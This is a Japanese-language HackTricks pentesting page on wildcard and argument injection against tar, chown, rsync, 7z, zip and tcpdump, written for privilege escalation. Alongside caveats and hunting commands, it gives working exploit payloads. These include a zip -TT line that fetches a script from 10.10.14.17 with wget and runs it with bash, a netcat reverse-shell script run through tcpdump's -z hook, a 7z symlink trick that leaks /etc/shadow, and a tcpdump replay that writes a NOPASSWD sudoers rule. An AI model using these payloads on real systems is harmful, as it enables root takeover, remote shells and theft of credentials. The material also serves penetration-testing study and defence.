# <span class="translation-source-anchor" id="wildcards-spare-tricks"></span>ワイルドカードの悪用テクニック

{{#include ../../banners/hacktricks-training.md}}

> ワイルドカード（別名*glob*）**引数インジェクション**は、特権スクリプトが、引用符で囲まれていない`tar`、`chown`、`rsync`、`zip`、`7z`などのUnixバイナリを、`*`のようなワイルドカード付きで実行すると発生します。  
> シェルはバイナリを実行する**前に**ワイルドカードを展開するため、作業ディレクトリ内にファイルを作成できる攻撃者は、`-`で始まるファイル名を細工し、それらが**データではなくオプションとして**解釈されるようにできます。これにより、任意のフラグやコマンドさえも事実上紛れ込ませることができます。<sup>[[6]](#references)</sup>
> このページでは、2026年までの有用なプリミティブと最新の研究を紹介します。

特権ジョブの調査については、[cronとsystemdタイマー](../processes-crontab-systemd-dbus/cron-and-systemd-timers.md)を参照してください。デーモン固有のrsyncの露出については、[rsyncのペネトレーションテスト](../../network-services-pentesting/873-pentesting-rsync.md)を参照してください。

## <span class="translation-source-anchor" id="chown--chmod"></span>所有者変更 / 権限変更

ワイルドカード展開時にオプションのように見えるファイル名を悪用し、`--reference`フラグを使うことで、**参照ファイルの所有者／グループやパーミッションビットをコピー**できます。<sup>[[6]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
# attacker-controlled directory
touch -- .drf.php
chmod 777 -- .drf.php
touch -- "--reference=.drf.php"   # ← filename becomes an argument
```

その後、root が次のようなコマンドを実行すると、

```bash
chown -R alice:alice *.php
chmod -R 644 *.php
```

展開された `--reference=.drf.php` が明示的に指定された所有者／モードを上書きするため、対象ファイルは `.drf.php` のメタデータを引き継ぎます（上記の設定では、攻撃者が書き込み可能になります）。<sup>[[6]](#references)</sup>

特権ヘルパー全体を確認してください。`chown`の行だけでは不十分です。所有者の変更によって set-user-ID ビットまたは set-group-ID ビットがクリアされることがあります。[POSIX では、特権が関係する場合の動作は実装定義とされています](https://pubs.opengroup.org/onlinepubs/9699919799.2013edition/functions/chown.html)。同じジョブ内で後続の `chmod` が先に選択されたファイルのビットを復元し、結果が変わる可能性もあります。これを実行可能な特権昇格経路と見なす前に、実際のコマンド順序、書き込み可能な glob ディレクトリ、影響を受けるファイルとリンクの挙動、変更後の所有者とモード、そしてマウントが set-user-ID を有効にするかを確認してください。ヘルパーの内容を読めなければ、これらの手順は不明のままです。

*PoC とツール*：[`wildpwn`](https://github.com/localh0t/wildpwn)（複合攻撃）。<sup>[[7]](#references)</sup>
詳細については、DefenseCode の古典的な論文も参照してください。<sup>[[6]](#references)</sup>

---

## <span class="translation-source-anchor" id="gnu-cp-in-a-privileged-script"></span>特権スクリプト内の GNU `cp`

低い権限のユーザーがそのディレクトリにファイル名を作成できる場合、呼び出し元が選択した作業ディレクトリから、`cp .version * /etc/app/staged/`のような裸の glob を使ってコピーする root 実行スクリプトを確認してください。GNU `cp` は、`*`から展開された、先頭がハイフンのファイル名をオプションとして解析することがあります。`--preserve=mode`オプションは新しいコピーにソースのモードビットを保持させることができ、`--target-directory`はコピー先を変更できます。いずれの影響についても、スクリプトの該当分岐、コピー先の状態、有効な権限、ファイルシステムのポリシー、GNU `cp`の動作を確認する必要があります。sudo ルールやスクリプトの記述だけでは、権限昇格が起きる証明にはなりません。オペランドの先頭に `./` を付けるか、`--` でオプション解析を終了すれば、GNU `cp` では先頭のハイフンがオプションとして解釈されるのを防げます（[GNU Coreutils FAQ](https://www.gnu.org/software/coreutils/faq/coreutils-faq.html)、[`cp` のマニュアル](https://www.gnu.org/software/coreutils/manual/html_node/cp-invocation.html)）。

---

## tar

### GNU tar

GNU tar の**チェックポイント**機能とチェックポイントアクションを悪用して、任意のコマンドを実行します。<sup>[[10]](#references)</sup>

```bash
# attacker-controlled directory
echo 'echo pwned > /tmp/pwn' > shell.sh
chmod +x shell.sh
touch -- "--checkpoint=1"
touch -- "--checkpoint-action=exec=sh shell.sh"
```

たとえば root が `tar -czf /root/backup.tgz *` を実行すると、`shell.sh`が root 権限で実行されます。<sup>[[10]](#references)</sup>

### <span class="translation-source-anchor" id="bsdtar--macos-compressor-override-caveat"></span>bsdtar／macOS の圧縮プログラム上書きに関する注意事項

最近の macOS に標準搭載されている `tar`（`libarchive` ベース）は、GNU tar の `--checkpoint` インターフェースを*提供していません*が、bsdtar では外部圧縮プログラムを選択するための **--use-compress-program** が文書化されています。<sup>[[11]](#references)</sup>

```bash
# macOS example
touch -- "--use-compress-program=sh"
```
特権スクリプトが `tar -cf backup.tar *` を実行すると、被害者の `PATH` を通じて `sh` が選択され、bsdtar はそれを圧縮プログラムとして起動します。<sup>[[11]](#references)</sup> これはオプションインジェクションの証明になりますが、それだけで 任意コマンドを確実に実行できる手段にはなりません。ワイルドカードで作られたファイル名には `/` を含められず、bsdtar が渡すのはアーカイブデータであって、攻撃者が指定したシェルコマンドではないためです。コード実行には、さらに `PATH` 経由で解決される実行ファイルを制御するか、有用なプログラムを指定できる別の引数経路が必要です。

---

## rsync

`rsync` では、`-e` や `--rsync-path` などのコマンドラインフラグを使って、リモートシェルまたはリモートバイナリを上書きできます。<sup>[[12]](#references)</sup>

```bash
# attacker-controlled directory
touch -- "-e sh shell.sh"        # -e <cmd> => use <cmd> instead of ssh
```

その後、root が `rsync -az * backup:/srv/` でディレクトリをアーカイブすると、注入されたフラグによってリモートシェルの仕組みを通じてシェルを実行できます。<sup>[[7]](#references)[[12]](#references)</sup>

*PoC*：[`wildpwn`](https://github.com/localh0t/wildpwn)（`rsync` モード）。

---

## <span class="translation-source-anchor" id="7-zip--7z--7za"></span>7-Zip／7z／7za

特権スクリプトがワイルドカードの前に `--` を付けて*防御的に*処理している場合でも（オプション解析を止めるため）、7-Zip CLI ではファイル名の先頭に `@` を付けて**ファイルリストファイル**を指定できます。これとシンボリックリンクを組み合わせると、*任意のファイルを外部に持ち出せます*。<sup>[[13]](#references)</sup>

```bash
# directory writable by low-priv user
cd /path/controlled
ln -s /etc/shadow   root.txt      # file we want to read
touch @root.txt                  # tells 7z to use root.txt as file list
```

root が次のようなコマンドを実行するとします：

```bash
7za a /backup/`date +%F`.7z -t7z -snl -- *
```

7-Zip は `root.txt`（→ `/etc/shadow`）をファイルリストとして読み込もうとし、処理を中断して**内容を stderr に出力します**。<sup>[[13]](#references)</sup>

7-Zip CLI は通常のファイル名と `@listfiles` の両方を位置引数として明示的に受け付けるため、`@root.txt` のようなリテラルなファイル名も特殊扱いされます。そのため、これは `-- *` を指定しても回避されません。<sup>[[13]](#references)</sup>

---

## zip

### <span class="translation-source-anchor" id="archive-name-injection-in-info-zip-zip--t"></span>Info-ZIP `zip -T` におけるアーカイブ名のインジェクション

特権ラッパーが攻撃者の指定した名前のアーカイブを `zip -T` で**テストする**場合にも、別の攻撃経路が存在します。ラッパーがその名前を引用符で囲んだ1つの引数として渡し、`*` を展開しない場合でも同様です。影響を受けるUnix版Info-ZIPのビルドでは、テスターの起動に使うコマンドにアーカイブのパス名が展開されます。その結果、アーカイブのエントリでも、注入された `-TT` オプションでもなく、アーカイブの**ファイル名**に含まれるシェルのメタ文字によって、ラッパーの権限でコードが実行される可能性があります。<sup>[[19]](#references)[[20]](#references)</sup>

インストール済みパッケージに修正が適用されているか確認してください。Debianでは `zip` 3.0-16で修正されており、ベンダーによるバックポートでは異なるバージョン番号が使われていることがあります。元の報告では、macOSの `zip` ビルドは影響を受けていませんでした。<sup>[[19]](#references)[[21]](#references)</sup>

影響を受けるビルドを使い、使い捨てのテストディレクトリでこの無害な検証を行うと、シェル構文を含むリテラルなファイル名のアーカイブが作成され、その後 `zip -T` でテストされます。マーカーファイルは、テスターのコマンドがシェルによって解釈されたことを示します。有効なアーカイブを作成する以上に、アーカイブの内容を**制御する必要はありません**。<sup>[[19]](#references)[[20]](#references)</sup>

```bash
printf 'test\n' > input.txt
zip "';id >marker;'.zip" input.txt
zip -T "';id >marker;'.zip"
cat marker
```

### <span class="translation-source-anchor" id="option-looking-member-filenames"></span>オプションのように見えるメンバーのファイル名

アプリケーションがユーザー制御のファイル名を（ワイルドカード経由、または`--`なしで名前を列挙して）`zip`に渡す場合に使える、実用的な基本手法がほかに2つあります。これらは、アーカイブのパス名ではなく、*メンバー*として渡される引数を制御する必要があります。<sup>[[2]](#references)[[3]](#references)</sup>

- テスト用フックを使った RCE：`-T` は「アーカイブをテスト」する機能を有効にし、`-TT <cmd>`でテスターを任意のプログラムに置き換えます（長い形式：`--unzip-command <cmd>`）。`-` で始まるファイル名を注入できる場合は、短いオプションの解析が機能するよう、フラグを別々のファイル名に分けてください。<sup>[[2]](#references)[[3]](#references)</sup>

```bash
# Attacker-controlled filenames (e.g., in an upload directory)
# 1) A file literally named: -T
# 2) A file named: -TT wget 10.10.14.17 -O s.sh; bash s.sh; echo x
# 3) Any benign file to include (e.g., data.pcap)
# When the privileged code runs: zip out.zip <files...>
# zip will execute: wget 10.10.14.17 -O s.sh; bash s.sh; echo x
```

説明
- `'-T -TT <cmd>'`のような単一のファイル名は試さないでください。短いオプションは文字ごとに解析されるため、失敗します。図のように個別のトークンを使ってください。<sup>[[3]](#references)</sup>
- アプリによってファイル名からスラッシュが削除される場合は、ホスト名または IP アドレスだけを指定して取得し（デフォルトのパスは `/index.html`）、`-O` でローカルに保存してから実行してください。<sup>[[3]](#references)</sup>
- `-sc`（処理後の argv を表示）または `-h2`（詳細なヘルプ）を使って解析をデバッグし、トークンがどのように処理されるか確認できます。<sup>[[3]](#references)</sup>

例（zip 3.0 でのローカル動作）。<sup>[[3]](#references)</sup>

```bash
zip test.zip -T '-TT wget 10.10.14.17/shell.sh' test.pcap    # fails to parse
zip test.zip -T '-TT wget 10.10.14.17 -O s.sh; bash s.sh' test.pcap  # runs wget + bash
```

- データの外部送信／漏えい：Web 層が `zip` の stdout／stderr を出力する場合（単純なラッパーでよくある）、`--help` などの注入フラグや、不正なオプションによるエラーが HTTP レスポンスに現れます。これにより、コマンドラインインジェクションを確認し、ペイロードの調整に役立てることができます。<sup>[[3]](#references)</sup>

---

## <span class="translation-source-anchor" id="additional-option-injection-candidates"></span>その他のオプション注入候補

特権ラッパーが書き込み可能なディレクトリをワイルドカードで展開する場合は、以下の既知のオプションフックを確認しましょう。<sup>[[15]](#references)[[16]](#references)[[17]](#references)</sup>

| バイナリ | 悪用するフラグ | 効果 |
| --- | --- | --- |
| `flock` | `-c <cmd>` | シェルにコマンド文字列を渡す |
| `git`   | `-c core.sshCommand=<cmd>` | Git の fetch/push で SSH の代わりに `<cmd>` を使う |
| `scp`   | `-S <program>` | SSH 互換の別の接続プログラムを使う |

これらのプリミティブは、定番の *tar/rsync/zip* 以外を調べる際にも役立ちます。

---

## <span class="translation-source-anchor" id="hunting-vulnerable-wrappers-and-jobs"></span>脆弱なラッパーとジョブを探す

最近の事例研究や検出ガイダンスから、ワイルドカード／argv インジェクションはもはや**cron + tar**だけの問題ではないことがわかります。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>同じ種類のバグは、次のような場所でも繰り返し見つかっています。

- 攻撃者が制御できるアップロードディレクトリから「すべてを zip/tar でダウンロード」するウェブ機能
- 攻撃者が制御できるファイル名やフィルター項目を受け取る**tcpdump**ラッパーを公開している、ベンダー製品／アプライアンスのデバッグシェル
- 書き込み可能なディレクトリに対して、`tar`、`rsync`、`7z`、`zip`、`chown`、`chmod`を呼び出すバックアップまたはローテーションのジョブ

トリアージに役立つコマンド（`pspy`の呼び出しでは、プロセス／ファイルイベントと間隔に関する、公式に記載されたフラグを使用します）。<sup>[[14]](#references)</sup>

```bash
# Hunt for interesting binaries fed with globs or positional user data
rg -n --hidden --follow \
  '(tar|bsdtar|rsync|zip|7z|7za|chown|chmod|tcpdump).*(\*|\$@|\$\*)' \
  /etc /opt /usr/local /srv 2>/dev/null

# Watch real argv during cron/systemd execution
pspy64 -pf -i 1000 | rg 'tar|rsync|zip|7z|tcpdump|chown|chmod'

# Sudoers rules that constrain one argument but still allow extra flags
sudo -l
rg -n 'tcpdump|zip|tar|rsync' /etc/sudoers /etc/sudoers.d 2>/dev/null
```

簡単な目安：

- 多くの GNU ツールでは`-- *`が有効な修正方法ですが、`7z`/`7za`には**使えません**。`@listfiles`は別途解析されるためです。<sup>[[13]](#references)</sup>
- `zip`では、ユーザーが制御できるファイル名をそのまま列挙するラッパーに注意してください。シェルの glob を使わなくても、短いオプションの分割（`-T` + `-TT <cmd>`）が有効です。<sup>[[2]](#references)[[3]](#references)</sup>
- `tcpdump`では、**出力ファイル名**、**ローテーション設定**、または**キャプチャファイルの再生**引数を制御できるラッパーに特に注意してください。<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="tcpdump-rotation-hooks--g-w-z-rce-via-argv-injection-in-wrappers"></span>tcpdump のローテーションフック（-G/-W/-z）：ラッパーの argv インジェクションによる RCE

制限付きシェルやベンダー製ラッパーが、「ファイル名」パラメーターなど、ユーザーが制御できる項目を厳密にクォート／検証せずに連結して`tcpdump`のコマンドラインを組み立てると、追加の`tcpdump`フラグを紛れ込ませることができます。`-G`（時間ベースのローテーション）、`-W`（ファイル数の上限）、および`-z <cmd>`（ローテーション後に実行するコマンド）の組み合わせにより、tcpdump を実行しているユーザー（アプライアンスでは root であることが多い）として任意のコマンドを実行できます。<sup>[[1]](#references)[[4]](#references)[[18]](#references)</sup>

Preconditions:

- `tcpdump`に渡される`argv`（たとえば`/debug/tcpdump --filter=... --file-name=<HERE>`のようなラッパーを介して）に影響を与えることができます。<sup>[[4]](#references)[[18]](#references)</sup>
- ラッパーは、ファイル名の項目に含まれるスペースや`-`で始まるトークンをサニタイズしません。<sup>[[4]](#references)</sup>

クラシックなPoC（書き込み可能なパスからリバースシェルスクリプトを実行）。<sup>[[4]](#references)[[18]](#references)</sup>

```sh
# Reverse shell payload saved on the device (e.g., USB, tmpfs)
cat > /mnt/disk1_1/rce.sh <<'EOF'
#!/bin/sh
rm -f /tmp/f; mknod /tmp/f p; cat /tmp/f|/bin/sh -i 2>&1|nc 192.0.2.10 4444 >/tmp/f
EOF
chmod +x /mnt/disk1_1/rce.sh

# Inject additional tcpdump flags via the unsafe "file name" field
/debug/tcpdump --filter="udp port 1234" \
  --file-name="test -i any -W 1 -G 1 -z /mnt/disk1_1/rce.sh"

# On the attacker host
nc -6 -lvnp 4444 &
# Then send any packet that matches the BPF to force a rotation
printf x | nc -u -6 [victim_ipv6] 1234
```

Details:

- `-G 1`は1秒ごとにローテーションし、`-W 1`はローテーション後のファイルが1つになった時点で停止します。ローテーション前に、キャプチャに一致するパケットが届く必要があります。<sup>[[18]](#references)</sup>
- `-z <cmd>`はローテーションのたびにローテーション後コマンドを1回実行し、閉じた保存ファイルのパスを引数として渡します。スクリプト／インタープリターの引数処理がペイロードと一致するようにしてください。<sup>[[18]](#references)</sup>

リムーバブルメディアを使わない方法：

- ファイルを書き込む別のプリミティブ（たとえば、出力リダイレクトが可能な別のコマンドラッパー）があれば、既知のパスにスクリプトを配置して`-z /path/script.sh`を実行してください。必要に応じて、スクリプト自体から`/bin/sh`を呼び出します。<sup>[[18]](#references)</sup>
- ベンダーのラッパーでローテーション後のパスを指定できる場合は、保存ファイルの引数を解釈するローテーション後コマンドと組み合わせた場合に限り、そのパス制御を監査してください。パスを制御できるだけでは、ファイルの内容は実行されません。<sup>[[18]](#references)</sup>

---

## <span class="translation-source-anchor" id="sudoers-tcpdump-with-wildcardsadditional-args--arbitrary-writeread-and-root"></span>sudoers：ワイルドカード／追加引数付きのtcpdump → 任意の書き込み／読み取りとroot権限

sudoersの設定ミスの例：<sup>[[3]](#references)</sup>

```text
(ALL : ALL) NOPASSWD: /usr/bin/tcpdump -c10 -w/var/cache/captures/*/<GUID-PATTERN> -F/var/cache/captures/filter.<GUID-PATTERN>
```

このルールでは、tcpdumpの仕様として文書化されたパーサーで、いくつものオプションが使用可能です。<sup>[[3]](#references)[[18]](#references)</sup>
- `*`のglobと制限の緩いパターンが制約するのは、最初の`-w`引数だけです。`tcpdump`は複数の`-w`オプションを受け付け、最後のものが有効になります。<sup>[[3]](#references)[[18]](#references)</sup>
- このルールでは他のオプションが制限されていないため、`-Z`、`-r`、`-V`なども使用できます。<sup>[[3]](#references)[[18]](#references)</sup>

関連するプリミティブを以下に示します。<sup>[[3]](#references)[[18]](#references)</sup>
- 2つ目の`-w`で出力先のパスを上書きします（最初の引数はsudoersの条件を満たすためだけに使います）。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ \
  -w /dev/shm/out.pcap \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- 最初の`-w`内でパストラバーサルを使い、制限されたディレクトリから抜け出します。<sup>[[3]](#references)</sup>

```bash
sudo tcpdump -c10 \
  -w/var/cache/captures/a/../../../../dev/shm/out \
  -F/var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-Z root`で出力の所有者を指定します（任意の場所にroot所有のファイルを作成できます）。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -w /dev/shm/root-owned \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

- `-r` 経由で細工したキャプチャをリプレイし、PCAP形式で書き込みます。`-w` の出力にはバイナリのPCAPヘッダーが含まれるため、一般的な任意バイト列の完全な書き込みには**なりません**。sudoers などのテキストコンシューマーは、ヘッダーを無効な構文として拒否しても、その後のペイロード行を受け入れる場合があります。この書き込みに依存する前に、コンシューマーの動作を確認してください。<sup>[[3]](#references)[[18]](#references)</sup>

<details>
<summary>sudoers 行を埋め込んだ PCAP をリプレイする</summary>

```bash
# On attacker box: craft a UDP packet stream that carries the target line
printf '\n\nfritz ALL=(ALL:ALL) NOPASSWD: ALL\n' > sudoers
sudo tcpdump -w sudoers.pcap -c10 -i lo -A udp port 9001 &
cat sudoers | nc -u 127.0.0.1 9001; kill %1

# On victim (sudoers rule allows tcpdump as above)
sudo tcpdump -c10 -w/var/cache/captures/a/ -Z root \
  -r sudoers.pcap -w /etc/sudoers.d/1111-aaaa \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
# The output begins with PCAP bytes; validate the target parser before using it.
```

</details>

- `-V <file>`で任意のファイルを読み取り、秘密情報を漏えいさせます（保存ファイルのリストを解釈します）。エラー診断メッセージに行がそのまま表示されることが多く、内容が漏えいします。<sup>[[3]](#references)[[18]](#references)</sup>

```bash
sudo tcpdump -c10 -w/var/cache/captures/a/ -V /root/root.txt \
  -w /tmp/dummy \
  -F /var/cache/captures/filter.aaaaaaaa-aaaa-aaaa-aaaa-aaaaaaaaaaaa
```

---



## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [GTFOBins - tcpdump](https://gtfobins.github.io/gtfobins/tcpdump/)
- [2] [GTFOBins - zip](https://gtfobins.github.io/gtfobins/zip/)
- [3] [0xdf - HTB Dump: Zip引数インジェクションによるRCE + tcpdumpのsudo設定ミスを悪用した権限昇格](https://0xdf.gitlab.io/2025/11/04/htb-dump.html)
- [4] [FiberGateway GR241AG - 完全なエクスプロイトチェーン](https://r0ny.net/FiberGateway-GR241AG-Full-Exploit-Chain/)
- [5] [Elastic - ワイルドカードインジェクションによるシェル実行の可能性を検出](https://www.elastic.co/guide/en/security/current/prebuilt-rule-8-19-20-potential-shell-via-wildcard-injection-detected.html)
- [6] [バック・トゥ・ザ・フューチャー：暴走するUnixワイルドカード（DefenseCode）](https://www.exploit-db.com/papers/33930)
- [7] [wildpwn](https://github.com/localh0t/wildpwn)
- [8] [GNU Coreutils `chown`の呼び出し](https://www.gnu.org/software/coreutils/manual/html_node/chown-invocation.html)
- [9] [GNU Coreutils `chmod`の呼び出し](https://www.gnu.org/software/coreutils/manual/html_node/chmod-invocation.html)
- [10] [GNU tarのチェックポイント](https://www.gnu.org/software/tar/manual/html_section/checkpoints.html)
- [11] [bsdtar(1)のマニュアル](https://man.freebsd.org/cgi/man.cgi?query=bsdtar&sektion=1)
- [12] [rsync(1)のマニュアル](https://download.samba.org/pub/rsync/rsync.1)
- [13] [7-Zipのコマンドライン構文](https://7-zip.opensource.jp/chm/cmdline/syntax.htm)
- [14] [pspy](https://github.com/DominicBreuker/pspy)
- [15] [flock(1)のマニュアル](https://kernel.googlesource.com/pub/scm/utils/util-linux/util-linux/+/refs/tags/v2.41.1/sys-utils/flock.1.adoc)
- [16] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [17] [OpenBSD `scp`のマニュアル](https://man.openbsd.org/scp)
- [18] [tcpdump(8)のマニュアル](https://man7.org/linux/man-pages/man8/tcpdump.8.html)
- [19] [Harry Sintonen - Info-ZIP のテストオプションによるコマンドインジェクション](https://sintonen.fi/advisories/infozip-test-option-command-injection.txt)
- [20] [oss-security - Info-ZIP のテストオプションによるコマンドインジェクションの開示](https://www.openwall.com/lists/oss-security/2026/08/14/1)
- [21] [Debian - Info-ZIPコマンドインジェクションの修正](https://sources.debian.org/data/main/z/zip/3.0-16/debian/patches/fix-command-injection.patch)
{{#include ../../banners/hacktricks-training.md}}
